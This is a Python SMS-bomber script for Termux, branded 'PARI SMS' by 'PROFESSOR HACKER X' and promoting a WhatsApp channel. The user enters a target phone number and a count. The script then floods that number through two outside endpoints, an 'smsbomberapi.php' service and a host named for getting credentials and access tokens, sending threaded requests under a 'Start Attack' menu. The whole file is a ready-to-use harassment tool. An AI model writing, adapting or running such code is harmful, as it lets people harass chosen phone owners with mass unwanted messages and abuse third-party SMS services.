import os
import time
import requests
import sys
from concurrent.futures import ThreadPoolExecutor

# Colors for Terminal
R = '\033[1;31m'  # Red
G = '\033[1;32m'  # Green
Y = '\033[1;33m'  # Yellow
C = '\033[1;36m'  # Cyan
W = '\033[1;37m'  # White
P = '\033[1;35m'  # Pink

def banner():
    os.system('clear')
    print(f"""
{P}  _____   _______  _____  _____  
 |  __ \ / _   _ \|  __ \|_   _| 
 | |__) | | | | | | |__) | | |   
 |  ___/| | | | | |  _  /  | |   
 | |    | |_| |_| | | \ \ _| |_  
 |_|    |_|     |_|_|  \_\_____| 
                                 
 {W}------------------------------------
 {G}BRAND: {W}PARI SMS {R}[VIBE EDITION]
 {G}OWNER: {W}PROFESSOR HACKER X
 {G}CHANNEL: {C}https://whatsapp.com/channel/0029VbBGjOwHLHQS9vUIIl27
 {W}------------------------------------
    """)

def send_request(number):
    # Your API Logic
    api1 = f"https://shadowscriptz.xyz/shadowapisv4/smsbomberapi.php?number={number}"
    api2 = f"https://get-wp-creds-json-and-access-token.onrender.com/code?number={number}"
    
    try:
        requests.get(api1, timeout=5)
        requests.get(api2, timeout=5)
        return True
    except:
        return False

def start_attack():
    banner()
    target = input(f"{Y}Enter Target (923xxxxxxxxx): {W}")
    if target == "00": sys.exit()
    
    try:
        limit = int(input(f"{Y}Enter Limit (e.g. 100): {W}"))
    except:
        limit = 10
        
    print(f"\n{G}[+] INITIALIZING SENDING...")
    time.sleep(1)
    
    sent = 0
    with ThreadPoolExecutor(max_workers=10) as executor:
        for _ in range(limit // 2):
            executor.submit(send_request, target)
            sent += 2
            print(f"\r{P}>> DISPATCHING PACKETS: {W}{sent}/{limit}", end="")
            time.sleep(0.05) # High speed delay

    print(f"\n\n{G}[SUCCESS] PROCESS COMPLETED!")
    input(f"\n{C}Press Enter to Return...")
    main_menu()

def main_menu():
    banner()
    print(f"{W}[1] Join WhatsApp Channel")
    print(f"{W}[2] Start Attack")
    print(f"{W}[00] Exit")
    
    choice = input(f"\n{P}PARI-SMS > {W}")
    
    if choice == "1":
        os.system("termux-open-url https://whatsapp.com/channel/0029VbBGjOwHLHQS9vUIIl27")
        main_menu()
    elif choice == "2":
        start_attack()
    elif choice == "00":
        print(f"{R}TERMINATING PROCESS...")
        sys.exit()
    else:
        main_menu()

if __name__ == "__main__":
    main_menu()
